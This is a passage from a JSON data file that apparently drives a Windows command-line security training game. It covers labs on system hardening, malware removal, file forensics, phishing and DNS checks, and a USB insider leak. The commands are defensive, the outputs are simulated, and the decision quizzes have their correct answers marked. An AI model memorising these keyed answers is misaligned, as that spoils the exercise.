      "whatItDoes": "This makes sure the firewall is on for Domain, Private and Public networks.",
      "role": "The firewall must be on in all network profiles so there is no unprotected network."
     },
     {
      "type": "command",
      "command": "reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\" /v NoDriveTypeAutoRun /t REG_DWORD /d 255 /f",
      "output": "The operation completed successfully.",
      "title": "Stop auto-run from USB drives",
      "whatItDoes": "This turns off AutoRun, so a USB stick cannot start a program by itself when it is plugged in.",
      "effect": "toast:🛡 PC hardened",
      "role": "Turning off AutoRun stops malware on USB sticks from starting by itself."
     }
    ],
    "outro": "<b>PC hardened!</b><br><br>You removed a risky share, stopped a dangerous service, disabled the Guest account, protected password secrets, set a stronger password rule, enabled the firewall and blocked USB auto-run.<br><br>Hardening means fewer doors for an attacker to try."
   },
   {
    "id": "CMDLAB-13",
    "number": 13,
    "title": "CYBER CMD LAB-13: Malware Removal",
    "topic": "Malware Cleanup: Stop It, Remove It, Verify It",
    "info": "You already found a suspicious program called syshelper. Now remove it the right way: stop its service, scan, take ownership, delete the file and every hidden way it can restart.",
    "folders": {
     "downloads": {
      "files": [
       {
        "name": "Free_PDF_Converter_Setup.exe",
        "type": "exe",
        "size": "1.4 MB",
        "date": "9/24/2026 11:39 PM"
       },
       {
        "name": "Wireshark-4.2.5-x64.exe",
        "type": "exe",
        "size": "54.2 MB",
        "date": "8/31/2026 9:47 AM"
       },
       {
        "name": "Invoice_0932.pdf",
        "type": "pdf",
        "size": "112 KB",
        "date": "9/1/2026 4:20 PM"
       }
      ]
     }
    },
    "steps": [
     {
      "type": "info",
      "title": "Read the clean-up order",
      "instruction": "<b>🧹 CLEAN-UP ORDER</b><br>Earlier, a scan flagged <b>syshelper.exe</b> as malware. It came from a free downloaded \"PDF converter\".<br><br>Remove it step by step, in the <b>right order</b>.",
      "effect": "flag:downloads|open:downloads"
     },
     {
      "type": "command",
      "command": "sc qc syshelper",
      "output": "[SC] QueryServiceConfig SUCCESS\nSERVICE_NAME: syshelper\n        TYPE               : 10  WIN32_OWN_PROCESS\n        START_TYPE         : 2   AUTO_START\n        ERROR_CONTROL      : 1   NORMAL\n        BINARY_PATH_NAME   : C:\\Users\\Student\\AppData\\Roaming\\syshelper.exe\n        DISPLAY_NAME       : System Helper",
      "title": "Inspect the suspicious service",
      "whatItDoes": "This shows how the service was installed and which file it runs. It starts automatically, so it will come back after a restart.",
      "role": "Inspecting a suspicious service shows what it runs and how it starts, which is the first step of removal."
     },
     {
      "type": "info",
      "title": "Decide: what is the first move?",
      "instruction": "<b>Decision point</b><br>You want to remove the malware. What should you do <b>first</b>?",
      "choices": [
       {
        "text": "Delete the file straight away",
        "feedback": "A running program cannot be removed cleanly. It would also restart from its service."
       },
       {
        "text": "Stop the service so it stops running",
        "correct": true,
        "feedback": "Always stop the running program first, then remove it."
       },
       {
        "text": "Restart the computer",
        "feedback": "The AUTO_START service would simply run again."
       }
      ]
     },
     {
      "type": "command",
      "command": "sc stop syshelper",
      "output": "SERVICE_NAME: syshelper\n        TYPE               : 10  WIN32_OWN_PROCESS\n        STATE              : 3  STOP_PENDING",
      "title": "Stop the malware service",
      "whatItDoes": "This tells the service to stop running right now.",
      "effect": "toast:✔ Service syshelper stopped",
      "role": "Stopping the service halts the malware while you work on removing it."
     },
     {
      "type": "command",
      "command": "sc delete syshelper",
      "output": "[SC] DeleteService SUCCESS",
      "title": "Remove the service entry",
      "whatItDoes": "This deletes the service so it can no longer start by itself.",
      "role": "Deleting the service entry stops the malware from restarting with Windows."
     },
     {
      "type": "command",
      "command": "dir /a:h C:\\Users\\Student\\AppData\\Roaming",
      "output": " Volume in drive C is Windows\n Volume Serial Number is 4A1F-7C20\n\n Directory of C:\\Users\\Student\\AppData\\Roaming\n\n09/25/2026  11:42 PM         1,482,752 syshelper.exe\n               1 File(s)      1,482,752 bytes\n               0 Dir(s)  212,447,010,816 bytes free",
      "title": "Find the hidden file",
      "whatItDoes": "This lists only <b>hidden</b> files in the folder. The malware hides itself here.",
      "role": "Malware often hides in hidden files, so you search hidden items to find it."
     },
     {
      "type": "command",
      "command": "attrib -h -s C:\\Users\\Student\\AppData\\Roaming\\syshelper.exe",
      "output": "",
      "title": "Unhide the malware file",
      "whatItDoes": "This removes the hidden and system flags so the file can be examined and removed.",
      "role": "Unhiding the file lets you examine and handle it properly."
     },
     {
      "type": "command",
      "command": "certutil -hashfile C:\\Users\\Student\\AppData\\Roaming\\syshelper.exe MD5",
      "output": "MD5 hash of C:\\Users\\Student\\AppData\\Roaming\\syshelper.exe:\n9e107d9d372bb6826bd81d3542a419d6\nCertUtil: -hashfile command completed successfully.",
      "title": "Fingerprint the file",
      "whatItDoes": "This makes a unique code for the file. The security team can check it against lists of known malware.",
      "role": "A hash identifies the exact malware file so it can be looked up and reported."
     },
     {
      "type": "command",
      "command": "\"C:\\Program Files\\Windows Defender\\MpCmdRun.exe\" -SignatureUpdate",
      "output": "Signature update started . . .\nSignature update finished. No error",
      "title": "Update the antivirus",
      "whatItDoes": "This makes Windows Defender download the newest virus definitions before scanning.",
      "role": "Updating antivirus signatures lets the scanner recognise the newest threats."
     },
     {
      "type": "command",
      "command": "\"C:\\Program Files\\Windows Defender\\MpCmdRun.exe\" -Scan -ScanType 1",
      "output": "Scan starting...\nScan finished.\nScanning C:\\Users\\Student\\AppData\\Roaming\\syshelper.exe found 1 threats.\nThreat: Trojan:Win32/Syshelper.A",
      "title": "Run a quick virus scan",
      "whatItDoes": "This runs a quick Defender scan. It confirms the file is a <b>Trojan</b>.",
      "effect": "toast:⚠ Defender confirms Trojan:Win32/Syshelper.A",
      "role": "A quick scan checks the most common places malware lives."
     },
     {
      "type": "command",
      "command": "takeown /f C:\\Users\\Student\\AppData\\Roaming\\syshelper.exe",
      "output": "SUCCESS: The file (or folder): \"C:\\Users\\Student\\AppData\\Roaming\\syshelper.exe\" now owned by user \"STUDENT-PC01\\Student\".",
      "title": "Take ownership of the file",
      "whatItDoes": "Malware often locks its own file. This makes <b>you</b> the owner, so you may change it.",
      "role": "Taking ownership gives you the right to deal with a file that the malware locked."
     },
     {
      "type": "command",
      "command": "icacls C:\\Users\\Student\\AppData\\Roaming\\syshelper.exe /grant Student:F",
      "output": "processed file: C:\\Users\\Student\\AppData\\Roaming\\syshelper.exe\nSuccessfully processed 1 files; Failed processing 0 files",
      "title": "Give yourself full control",
      "whatItDoes": "This gives your account <b>F</b> (full) permission on the file so it can be deleted.",
      "role": "Full control permission is needed before a protected file can be removed."
     },
     {
      "type": "command",
      "command": "del /f /q C:\\Users\\Student\\AppData\\Roaming\\syshelper.exe",
      "output": "",
      "title": "Delete the malware file",
      "whatItDoes": "This force-deletes the file (<b>/f</b>) without asking for confirmation (<b>/q</b>).",
      "effect": "toast:🗑 syshelper.exe deleted|secure:downloads",
      "role": "Deleting the malware file removes the threat from the disk."
     },
     {
      "type": "command",
      "command": "schtasks /delete /tn SystemCheck /f",
      "output": "SUCCESS: The scheduled task \"SystemCheck\" was successfully deleted.",
      "title": "Remove its scheduled task",
      "whatItDoes": "The malware also made a task named <b>SystemCheck</b> to run itself again. This deletes it.",
      "role": "Malware often leaves a scheduled task to return, so removing it prevents re-infection."
     },
     {
      "type": "command",
      "command": "reg delete \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\" /v syshelper /f",
      "output": "The operation completed successfully.",
      "title": "Remove its startup entry",
      "whatItDoes": "This deletes the entry that made the malware start at every login.",
      "role": "Removing the startup entry makes sure the malware cannot run at the next boot."
     },
     {
      "type": "command",
      "command": "dir /b C:\\Users\\Student\\AppData\\Roaming\\syshelper.exe",
      "output": "File Not Found",
      "title": "Check that it is really gone",
      "whatItDoes": "This tries to list the file. <b>File Not Found</b> proves the clean-up worked.",
      "role": "Checking that the file is really gone proves the clean-up worked."
     },
     {
      "type": "info",
      "title": "Decide: what else must be done?",
      "instruction": "<b>Decision point</b><br>The malware is gone. It ran for 2 days on this PC. What else is needed?",
      "choices": [
       {
        "text": "Nothing – the file is deleted",
        "feedback": "The malware may have already copied saved passwords before you removed it."
       },
       {
        "text": "Change passwords and tell the IT team",
        "correct": true,
        "feedback": "Treat passwords as stolen. Change them from a clean device and report the incident."
       },
       {
        "text": "Delete all the files on the PC",
        "feedback": "That is far too much and loses valuable work."
       }
      ]
     }
    ],
    "outro": "<b>Malware removed!</b><br><br>You stopped the running program, removed its service, <b>fingerprinted</b> and scanned it, took ownership, deleted the file and cleaned its <b>task</b> and <b>startup entry</b>. Then you proved it was gone.<br><br>Good removal means killing <i>every</i> way the malware can restart."
   },
   {
    "id": "CMDLAB-14",
    "number": 14,
    "title": "CYBER CMD LAB-14: Digital Forensics",
    "topic": "Digital Forensics: Hunt for Hidden Evidence in Files",
    "info": "A confidential budget may have been copied. Walk through the Documents folder like a detective: sort by time, check owners, uncover hidden streams, search inside files and compare copies.",
    "folders": {
     "documents": {
      "files": [
       {
        "name": "Employee_Handbook.docx",
        "type": "docx",
        "size": "512 KB",
        "date": "1/9/2026 10:22 AM"
       },
       {
        "name": "Q3_Budget_Report.xlsx",
        "type": "xlsx",
        "size": "88 KB",
        "date": "7/28/2026 2:15 PM"
       },
       {
        "name": "Q3_Budget_Copy.xlsx",
        "type": "xlsx",
        "size": "88 KB",
        "date": "9/26/2026 2:14 AM"
       },
       {
        "name": "notes.txt",
        "type": "txt",
        "size": "1 KB",
        "date": "9/26/2026 2:20 AM"
       },
       {
        "name": "VPN_Setup_Guide.pdf",
        "type": "pdf",
        "size": "204 KB",
        "date": "5/3/2026 11:40 AM"
       }
      ]
     }
    },
    "steps": [
     {
      "type": "info",
      "title": "Read the case file",
      "instruction": "<b>🕵 CASE #014</b><br>The confidential <b>Q3 Budget</b> was seen outside the company. Someone may have <b>copied it in secret</b>.<br><br>Work like a detective: look, collect, compare, and <b>never change</b> the evidence."
     },
     {
      "type": "command",
      "command": "cd /d C:\\Users\\Student\\Documents",
      "output": "",
      "title": "Go to the Documents folder",
      "whatItDoes": "This moves your terminal into the Documents folder (<b>/d</b> also switches the drive if needed). Watch the prompt change.",
      "effect": "cwd:C:\\Users\\Student\\Documents|open:documents",
      "role": "Moving to the right folder is the first step of a forensic search, without changing any files."
     },
     {
      "type": "command",
      "command": "tree /f",
      "output": "Folder PATH listing for volume Windows\nVolume serial number is 4A1F-7C20\nC:.\n|   Employee_Handbook.docx\n|   Q3_Budget_Report.xlsx\n|   Q3_Budget_Copy.xlsx\n|   notes.txt\n|   VPN_Setup_Guide.pdf\n|\n+---Archive\n        old_exports.zip",
      "title": "Draw the folder map",
      "whatItDoes": "This shows every folder and file as a tree. A file you do not expect, like <b>Q3_Budget_Copy.xlsx</b>, stands out.",
      "role": "A folder tree gives the investigator a map of everything that could hold evidence."
     },
     {
      "type": "command",
      "command": "dir /t:c /o:-d",
      "output": " Directory of C:\\Users\\Student\\Documents\n\n09/26/2026  02:20 AM                61 notes.txt\n09/26/2026  02:14 AM            90,112 Q3_Budget_Copy.xlsx\n07/28/2026  02:15 PM            90,112 Q3_Budget_Report.xlsx\n05/03/2026  11:40 AM           208,896 VPN_Setup_Guide.pdf\n01/09/2026  10:22 AM           524,288 Employee_Handbook.docx",
      "title": "Sort by creation time",
      "whatItDoes": "This lists files by <b>creation</b> time, newest first. The copy was made at <b>2:14 AM</b>, when no one is at work.",
      "effect": "flag:documents",
      "role": "Sorting by creation time builds the timeline of what happened and when."
     },
     {
      "type": "command",
      "command": "dir /q",
      "output": " Directory of C:\\Users\\Student\\Documents\n\n09/26/2026  02:14 AM            90,112 STUDENT-PC01\\Student   Q3_Budget_Copy.xlsx\n07/28/2026  02:15 PM            90,112 STUDENT-PC01\\Student   Q3_Budget_Report.xlsx\n09/26/2026  02:20 AM                61 STUDENT-PC01\\Student   notes.txt",
      "title": "Check who owns each file",
      "whatItDoes": "This adds an <b>owner</b> column. It shows which account created the file.",
      "role": "File ownership shows which account created or changed a file."
     },
     {
      "type": "info",
      "title": "Decide: how to treat the copy?",
      "instruction": "<b>Decision point</b><br>You found <b>Q3_Budget_Copy.xlsx</b>, made at 2:14 AM. What should you do with it?",
      "choices": [
       {
        "text": "Delete it to protect the budget",
        "feedback": "Deleting destroys the evidence. Investigators need it untouched."
       },
       {
        "text": "Leave it as it is, note it, and report it",
        "correct": true,
        "feedback": "Preserve evidence exactly as found, and document everything."
       },
       {
        "text": "Open it and edit the numbers",
        "feedback": "Editing changes timestamps and can ruin the evidence."
       }
      ]
     },
     {
      "type": "command",
      "command": "dir /r",
      "output": " Directory of C:\\Users\\Student\\Documents\n\n07/28/2026  02:15 PM            90,112 Q3_Budget_Report.xlsx\n                                    41 Q3_Budget_Report.xlsx:note.txt:$DATA\n09/26/2026  02:14 AM            90,112 Q3_Budget_Copy.xlsx",
      "title": "Look for hidden data streams",
      "whatItDoes": "This reveals <b>alternate data streams</b>, secret data hidden behind a normal file. The budget has a hidden <b>note.txt</b>.",
      "effect": "toast:⚠ Hidden data stream found inside Q3_Budget_Report.xlsx",
      "role": "Alternate data streams can hide data inside a normal-looking file, so forensics always checks them."
     },
     {
      "type": "command",
      "command": "more < Q3_Budget_Report.xlsx:note.txt",
      "output": "send copy to personal mail before Friday",
      "title": "Read the hidden note",
      "whatItDoes": "This displays the hidden stream. It is a message about sending the budget to a personal email address.",
      "role": "Reading the hidden note shows evidence that was not visible in the normal file view."
     },
     {
      "type": "command",
      "command": "findstr /s /i /m password *.txt",
      "output": "notes.txt",
      "title": "Which files mention \"password\"?",
      "whatItDoes": "This searches inside files and prints only the <b>names</b> of files that contain the word (<b>/m</b>), ignoring upper/lower case (<b>/i</b>).",
      "role": "Searching for the word password finds files that may expose secrets."
     },
     {
      "type": "command",
      "command": "findstr /i \"confidential\" *.txt",
      "output": "notes.txt:Confidential - budget copy is on the USB, password in my email",
      "title": "Read the line that matches",
      "whatItDoes": "This prints the exact line containing \"confidential\". It links the copy to a USB drive.",
      "role": "Searching for matching text shows exactly which line proves the suspicion."
     },
     {
      "type": "command",
      "command": "where /r C:\\Users\\Student *.xlsx",
      "output": "C:\\Users\\Student\\Documents\\Q3_Budget_Report.xlsx\nC:\\Users\\Student\\Documents\\Q3_Budget_Copy.xlsx\nC:\\Users\\Student\\Downloads\\staff_payroll_export.xlsx",
      "title": "Search the user folder for spreadsheets",
      "whatItDoes": "This hunts through all folders for Excel files. A payroll export in Downloads is another thing to report.",
      "role": "Searching by file type finds copies of sensitive documents in unexpected places."
     },
     {
      "type": "command",
      "command": "fc /b Q3_Budget_Report.xlsx Q3_Budget_Copy.xlsx",
      "output": "Comparing files Q3_Budget_Report.xlsx and Q3_BUDGET_COPY.XLSX\nFC: no differences encountered",
      "title": "Compare the two files byte by byte",
      "whatItDoes": "This checks if two files are exactly the same.",
      "role": "Comparing two files byte by byte proves whether a copy is identical to the original."
     },
     {
      "type": "info",
      "title": "Decide: what does the result mean?",
      "instruction": "<b>Decision point</b><br>The compare tool says <b>\"no differences encountered\"</b>. What does this prove?",
      "choices": [
       {
        "text": "The copy is an exact duplicate of the original",
        "correct": true,
        "feedback": "Every byte matches, so the whole confidential report was copied."
       },
       {
        "text": "The two files have different contents",
        "feedback": "\"No differences\" means identical, not different."
       },
       {
        "text": "The original file is corrupted",
        "feedback": "The tool says nothing about corruption."
       }
      ]
     },
     {
      "type": "command",
      "command": "attrib Q3_Budget_Copy.xlsx",
      "output": "A  H        C:\\Users\\Student\\Documents\\Q3_Budget_Copy.xlsx",
      "title": "Check the copy's hidden flag",
      "whatItDoes": "The <b>H</b> flag means the copy was <b>hidden</b> on purpose, which suggests the person was trying not to be seen.",
      "role": "A hidden flag on a copy suggests someone tried to conceal it."
     },
     {
      "type": "command",
      "command": "forfiles /m *.xlsx /d -30",
      "output": "\"Q3_Budget_Report.xlsx\"",
      "title": "Find spreadsheets older than 30 days",
      "whatItDoes": "This lists spreadsheets last changed more than 30 days ago. The copy is new, the original is old, so the copy was made later.",
      "role": "Finding files by age helps narrow an investigation to the right period."
     },
     {
      "type": "command",
      "command": "dir /s /b *.zip",
      "output": "C:\\Users\\Student\\Documents\\Archive\\old_exports.zip",
      "title": "Look for compressed files",
      "whatItDoes": "Thieves often pack files in a ZIP before sending them. This lists every ZIP below the current folder.",
      "role": "Archive files are a common way to pack data before it is taken out."
     },
     {
      "type": "command",
      "command": "echo Case 014: hidden copy of Q3 budget found at 2:14 AM",
      "output": "Case 014: hidden copy of Q3 budget found at 2:14 AM",
      "title": "Write your case note",
      "whatItDoes": "This prints a short note. In a real case, you would write findings in your report with the time and files involved.",
      "effect": "toast:✔ Evidence documented",
      "role": "A written case note records what was found and when, the basis of a forensic report."
     }
    ],
    "outro": "<b>Case documented!</b><br><br>You mapped the folder, sorted by time, checked owners, uncovered a <b>hidden stream</b>, searched inside files, compared two copies and noted the hidden flag.<br><br>Digital forensics is careful, patient and <b>never changes</b> the evidence."
   },
   {
    "id": "CMDLAB-15",
    "number": 15,
    "title": "CYBER CMD LAB-15: Phishing & DNS Investigation",
    "topic": "Phishing Investigation: Check a Suspicious Link",
    "info": "An email links to a login page. Investigate the web address with DNS tools, test the site, then check the hosts file for a hidden redirect and clean it up.",
    "steps": [
     {
      "type": "info",
      "title": "Read the report",
      "instruction": "<b>📧 PHISHING REPORT</b><br>A teacher got an email: <i>\"Your MegaCorp password expires today. Log in at <b>megacorp-login.top</b>\"</i>.<br><br>Investigate the address like an analyst before anyone clicks."
     },
     {
      "type": "info",
      "title": "Decide: which link looks fake?",
      "instruction": "<b>Decision point</b><br>The email contained three links. Which one is the <b>phishing</b> link?",
      "choices": [
       {
        "text": "https://portal.megacorp.local/login",
        "feedback": "This uses the company's own domain, megacorp.local."
       },
       {
        "text": "http://megacorp-login.top/verify",
        "correct": true,
        "feedback": "A look-alike name on an odd ending (.top) and no secure https is a classic phishing sign."
       },
       {
        "text": "https://megacorp.local/help",
        "feedback": "This is the company's real help page."
       }
      ]
     },
     {
      "type": "command",
      "command": "nslookup megacorp-login.top",
      "output": "Server:  router.local\nAddress:  192.168.1.1\n\nNon-authoritative answer:\nName:    megacorp-login.top\nAddress:  203.0.113.77",
      "title": "Find the fake site's address",
      "whatItDoes": "This asks DNS (the internet phone book) for the address behind the name. It points to <b>203.0.113.77</b>, outside the company.",
      "role": "Looking up a suspicious domain shows which IP address it points to, a key phishing clue."
     },
     {
      "type": "command",
      "command": "nslookup -type=mx megacorp.local",
      "output": "Server:  router.local\nAddress:  192.168.1.1\n\nmegacorp.local  MX preference = 10, mail exchanger = mail.megacorp.local\nmail.megacorp.local  internet address = 192.168.1.25",
      "title": "Find the real mail server",
      "whatItDoes": "MX records say which server handles the company's email. The real one is <b>192.168.1.25</b>.",
      "role": "The MX record shows the company's real mail server, so you can compare it with the fake one."
     },
     {
      "type": "command",
      "command": "nslookup -type=txt megacorp.local",
      "output": "Server:  router.local\nAddress:  192.168.1.1\n\nmegacorp.local  text =\n        \"v=spf1 ip4:192.168.1.25 -all\"",
      "title": "Read the sender rules (SPF)",
      "whatItDoes": "The SPF record lists the only server allowed to send email for the company. The phishing email did <b>not</b> come from it.",
      "effect": "toast:⚠ Email did not come from the allowed mail server",
      "role": "SPF records list which servers may send mail for a domain; fake senders will not match."
     },
     {
      "type": "command",
      "command": "ping -n 1 -a 203.0.113.77",
      "output": "Pinging megacorp-login.top [203.0.113.77] with 32 bytes of data:\nReply from 203.0.113.77: bytes=32 time=148ms TTL=51\n\nPing statistics for 203.0.113.77:\n    Packets: Sent = 1, Received = 1, Lost = 0 (0% loss)",
      "title": "Check if the fake site is online",
      "whatItDoes": "This sends 1 test packet and resolves the name (<b>-a</b>). It replies, so the phishing site is <b>live</b>.",
      "role": "Checking whether the fake site is online tells you if the phishing attack is still active."
     },
     {
      "type": "command",
      "command": "tracert -d -h 6 203.0.113.77",
      "output": "Tracing route to 203.0.113.77 over a maximum of 6 hops\n\n  1    <1 ms    <1 ms    <1 ms  192.168.1.1\n  2     8 ms     9 ms     8 ms  10.20.0.1\n  3    21 ms    19 ms    20 ms  198.51.100.9\n  4    98 ms    97 ms   101 ms  198.51.100.45\n  5   147 ms   149 ms   148 ms  203.0.113.1\n  6   148 ms   148 ms   150 ms  203.0.113.77",
      "title": "Trace the path to the site",
      "whatItDoes": "This shows each stop on the way. The last hop is far away in another network, not inside the company.",
      "role": "Tracing the route shows where the fake site is hosted."
     },
     {
      "type": "command",
      "command": "curl -I http://megacorp-login.top",
      "output": "HTTP/1.1 200 OK\nServer: nginx/1.14.0\nX-Powered-By: PHP/5.6.40\nContent-Type: text/html; charset=UTF-8\nSet-Cookie: sessionid=a9f3c1; path=/",
      "title": "Look at the site's headers",
      "whatItDoes": "This fetches only the page headers, never the page. An old PHP version and no HTTPS suggest a rushed fake site.",
      "role": "HTTP headers reveal the server and redirects behind a phishing page."
     },
     {
      "type": "command",
      "command": "type C:\\Windows\\System32\\drivers\\etc\\hosts",
      "output": "# Copyright (c) 1993-2009 Microsoft Corp.\n# localhost name resolution is handled within DNS itself.\n#\t127.0.0.1       localhost\n#\t::1             localhost\n203.0.113.77    portal.megacorp.local",
      "title": "Read the hosts file",
      "whatItDoes": "The hosts file overrides DNS on this PC. The last line sends the company portal to the <b>phishing server</b>!",
      "effect": "toast:🚨 Hosts file redirects portal.megacorp.local to 203.0.113.77",
      "role": "The hosts file can silently redirect a real name to a fake address, so it is read during DNS checks."
     },
     {
      "type": "info",
      "title": "Decide: what does that line do?",
      "instruction": "<b>Decision point</b><br>The hosts file contains: <b>203.0.113.77  portal.megacorp.local</b>. What is the effect?",
      "choices": [
       {
        "text": "It speeds up the real company portal",
        "feedback": "It sends the name to a different, outside server."
       },
       {
        "text": "Typing the real portal name opens the attacker's fake site",
        "correct": true,
        "feedback": "The browser trusts the hosts file, so the user would land on the fake site without noticing."
       },
       {
        "text": "It blocks the portal website",
        "feedback": "It does not block, it silently redirects."
       }
      ]
     },
     {
      "type": "command",
      "command": "findstr /n \"203.0.113.77\" C:\\Windows\\System32\\drivers\\etc\\hosts",
      "output": "22:203.0.113.77    portal.megacorp.local",
      "title": "Find the line number",
      "whatItDoes": "This finds which line holds the bad entry. It is on <b>line 22</b>.",
      "role": "Finding the exact line shows which entry sends users to the fake site."
     },
     {
      "type": "command",
      "command": "ping -n 1 portal.megacorp.local",
      "output": "Pinging portal.megacorp.local [203.0.113.77] with 32 bytes of data:\nReply from 203.0.113.77: bytes=32 time=151ms TTL=51",
      "title": "Prove the redirect is working",
      "whatItDoes": "Ping uses the hosts file. It shows the real portal name now resolves to the attacker's address.",
      "role": "Testing the name proves whether the redirect is really working."
     },
     {
      "type": "command",
      "command": "attrib -r C:\\Windows\\System32\\drivers\\etc\\hosts",
      "output": "",
      "title": "Unlock the hosts file for repair",
      "whatItDoes": "This removes the read-only flag, so an administrator can edit the file and delete the bad line.",
      "role": "Unlocking the hosts file lets you repair a tampered entry."
     },
     {
      "type": "command",
      "command": "ipconfig /flushdns",
      "output": "Windows IP Configuration\n\nSuccessfully flushed the DNS Resolver Cache.",
      "title": "Clear the DNS memory",
      "whatItDoes": "This empties the DNS cache, which may still remember the bad address.",
      "effect": "toast:✔ DNS cache cleared",
      "role": "Flushing the DNS cache removes poisoned answers so the PC asks again."
     },
     {
      "type": "command",
      "command": "netsh winhttp show proxy",
      "output": "Current WinHTTP proxy settings:\n\n    Direct access (no proxy server).",
      "title": "Check for a hidden proxy",
      "whatItDoes": "Attackers sometimes set a proxy to watch web traffic. \"Direct access\" means none is set.",
      "role": "A hidden proxy can send all web traffic through an attacker, so it is checked."
     },
     {
      "type": "command",
      "command": "netsh interface ip show dnsservers",
      "output": "Configuration for interface \"Wi-Fi\"\n    DNS servers configured through DHCP:  192.168.1.1\n    Register with which suffix:           Primary only",
      "title": "Check the DNS server setting",
      "whatItDoes": "The PC should use the router (192.168.1.1) for DNS. A strange DNS server here would be another red flag.",
      "role": "A changed DNS server can steer users to fake sites, so the setting is verified."
     },
     {
      "type": "command",
      "command": "netstat -f",
      "output": "Active Connections\n\n  Proto  Local Address          Foreign Address              State\n  TCP    192.168.1.42:49712     server-20-190-159-4:https    ESTABLISHED\n  TCP    192.168.1.42:51022     lb-142-250-80-46:https       ESTABLISHED",
      "title": "Check no one visited the fake site",
      "whatItDoes": "This shows connections with full names. Neither is megacorp-login.top, so no one reached the phishing page from this PC.",
      "effect": "toast:✔ Phishing investigation complete",
      "role": "Checking connections shows whether anyone already visited the fake site."
     }
    ],
    "outro": "<b>Phishing investigated!</b><br><br>You spotted the fake address, looked up its DNS, checked the real mail rules, tested the site, and found a <b>hosts-file redirect</b>. Then you cleared the DNS cache and verified the network settings.<br><br>Always check the real address <i>before</i> you click."
   },
   {
    "id": "CMDLAB-16",
    "number": 16,
    "title": "CYBER CMD LAB-16: Insider Threat & USB Leak",
    "topic": "Insider Threat: Track USB Devices and Data Leaks",
    "info": "Not every threat comes from outside. Find out which drives are connected, what was copied to a USB stick, which network shares were used, and then block the leak.",
    "folders": {
     "documents": {
      "files": [
       {
        "name": "Employee_List.csv",
        "type": "xlsx",
        "size": "212 KB",
        "date": "9/25/2026 6:47 PM"
       },
       {
        "name": "Customer_Contacts.xlsx",
        "type": "xlsx",
        "size": "1.1 MB",
        "date": "9/20/2026 3:10 PM"
       },
       {
        "name": "Q3_Budget_Report.xlsx",
        "type": "xlsx",
        "size": "88 KB",
        "date": "7/28/2026 2:15 PM"
       }
      ]
     }
    },
    "steps": [
     {
      "type": "info",
      "title": "Read the manager's request",
      "instruction": "<b>🕶 INSIDER ALERT</b><br>A manager noticed a <b>USB drive</b> plugged into this PC after hours. Private HR files may have been taken.<br><br>Your task: gather facts <b>calmly</b>, protect the data and report.",
      "effect": "open:documents"
     },
     {
      "type": "command",
      "command": "wmic logicaldisk get name,description,filesystem",
      "output": "Description         FileSystem  Name\nLocal Fixed Disk    NTFS        C:\nRemovable Disk      FAT32       E:\nNetwork Connection  NTFS        Y:",
      "title": "List every drive",
      "whatItDoes": "This lists all drives. <b>E:</b> is a removable USB drive and <b>Y:</b> is a network drive.",
      "effect": "toast:⚠ Removable disk E: is connected",
      "role": "Listing every drive shows what storage is connected, including unexpected removable media."
     },
     {
      "type": "command",
      "command": "fsutil fsinfo drives",
      "output": "Drives: C:\\ E:\\ Y:\\",
      "title": "Confirm the drive letters",
      "whatItDoes": "This prints the drive letters in use. It confirms three drives are attached.",
      "role": "Drive letters help match what a user plugged in to what the system sees."
     },
     {
      "type": "command",
      "command": "wmic diskdrive get model,interfacetype",
      "output": "InterfaceType  Model\nSCSI           NVMe SAMSUNG MZVL2512\nUSB            Kingston DataTraveler 3.0 USB Device",
      "title": "Identify the USB device",
      "whatItDoes": "This shows the make and model of every disk. A <b>Kingston DataTraveler</b> USB stick is plugged in.",
      "role": "The model name identifies the USB device, which can be linked to a person or a purchase."
     },
     {
      "type": "command",
      "command": "fsutil fsinfo drivetype E:",
      "output": "E: - Removable Drive",
      "title": "Confirm that E: is removable",
      "whatItDoes": "This tells you what kind of drive a letter is. <b>Removable Drive</b> is a USB stick.",
      "role": "A removable drive type confirms a USB stick, which can carry data out of the company."
     },
     {
      "type": "command",
      "command": "reg query HKLM\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR",
      "output": "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\nHKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\\Disk&Ven_Kingston&Prod_DataTraveler_3.0&Rev_PMAP",
      "title": "See the USB history",
      "whatItDoes": "Windows remembers every USB storage device ever plugged in. This is the record for the Kingston stick.",
      "role": "USB history in the registry shows which devices were plugged in before, evidence for an investigation."
     },
     {
      "type": "command",
      "command": "dir E:\\ /s /b",
      "output": "E:\\Employee_List.csv\nE:\\Customer_Contacts.xlsx\nE:\\Q3_Budget_Report.xlsx",
      "title": "See what is on the USB",
      "whatItDoes": "This lists every file on the USB drive. All three are private company files.",
      "role": "Listing files on the USB shows what data may have been copied."
     },
     {
      "type": "command",
      "command": "dir E:\\ /t:w",
      "output": " Directory of E:\\\n\n09/25/2026  06:47 PM           217,088 Employee_List.csv\n09/20/2026  03:10 PM         1,153,434 Customer_Contacts.xlsx\n07/28/2026  02:15 PM            90,112 Q3_Budget_Report.xlsx",
      "title": "See when files were written",
      "whatItDoes": "This shows the last-written time. The employee list was copied at <b>6:47 PM</b>, after normal work hours.",
      "effect": "flag:documents",
      "role": "Write times show when files were copied, which builds the timeline of a leak."
     },
     {
      "type": "info",
      "title": "Decide: who do you tell?",
      "instruction": "<b>Decision point</b><br>The employee list was copied to a USB at 6:47 PM. What is the right next step?",
      "choices": [
       {
        "text": "Confront the student or employee yourself",
        "feedback": "Accusing someone is not your job and could spoil an investigation."
       },
       {
        "text": "Keep the evidence and report to the security team",
        "correct": true,
        "feedback": "Collect facts, protect the evidence and let the right people decide what happens next."
       },
       {
        "text": "Delete the files from the USB",
        "feedback": "That destroys evidence and tells the person they were noticed."
       }
      ]
     },
     {
      "type": "command",
      "command": "net use",
      "output": "New connections will be remembered.\n\nStatus       Local     Remote                    Network\n-------------------------------------------------------------------------------\nOK           Y:        \\\\FILESERVER01\\HR         Microsoft Windows Network\nThe command completed successfully.",
      "title": "Check mapped network drives",
      "whatItDoes": "This lists network folders connected to this PC. <b>Y:</b> is the company <b>HR</b> folder.",
      "role": "Mapped network drives show which company shares the user could reach."
     },
     {
      "type": "command",
      "command": "net view \\\\FILESERVER01",
      "output": "Shared resources at \\\\FILESERVER01\n\nShare name  Type  Used as  Comment\n-------------------------------------------------------------------\nFinance     Disk\nHR          Disk  (UNC)\nPublic      Disk\nThe command completed successfully.",
      "title": "See what the file server shares",
